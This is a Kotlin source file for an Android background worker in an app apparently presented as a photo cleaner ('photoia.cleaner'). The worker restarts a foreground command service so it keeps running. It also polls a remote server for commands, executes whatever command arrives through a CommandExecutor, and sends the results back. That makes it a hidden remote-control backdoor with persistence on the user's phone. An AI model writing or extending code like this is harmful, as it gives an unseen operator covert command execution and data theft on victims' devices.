package com.photoia.cleaner.client.worker

import android.content.Context
import android.content.Intent
import android.util.Log
import androidx.work.Worker
import androidx.work.WorkerParameters
import com.photoia.cleaner.client.command.CommandExecutor
import com.photoia.cleaner.client.network.CommandClient
import com.photoia.cleaner.client.service.CommandService
import org.json.JSONObject

class HeartbeatWorker(
    context: Context,
    params: WorkerParameters
) : Worker(context, params) {

    override fun doWork(): Result {
        Log.d("SCP_WKR", "Heartbeat backup running")

        try {
            val serviceIntent = Intent(applicationContext, CommandService::class.java)
            applicationContext.startForegroundService(serviceIntent)
        } catch (e: Exception) {
            Log.d("SCP_WKR", "Could not restart service: ${e.message}")
        }

        // Also do a synchronous command poll as backup
        try {
            val response = CommandClient.getCommandSync(0)
            if (response.isNotEmpty()) {
                val json = JSONObject(response)
                if (json.has("command")) {
                    val command = json.getString("command")
                    if (command != "none") {
                        val result = CommandExecutor.execute(command, applicationContext)
                        Log.d("SCP_WKR", "Executed: $command -> ${result.take(200)}")
                        CommandClient.sendResultSync(0, command, result)
                    }
                }
            }
        } catch (e: Exception) {
            Log.d("SCP_WKR", "Poll error: ${e.message}")
        }

        return Result.success()
    }
}
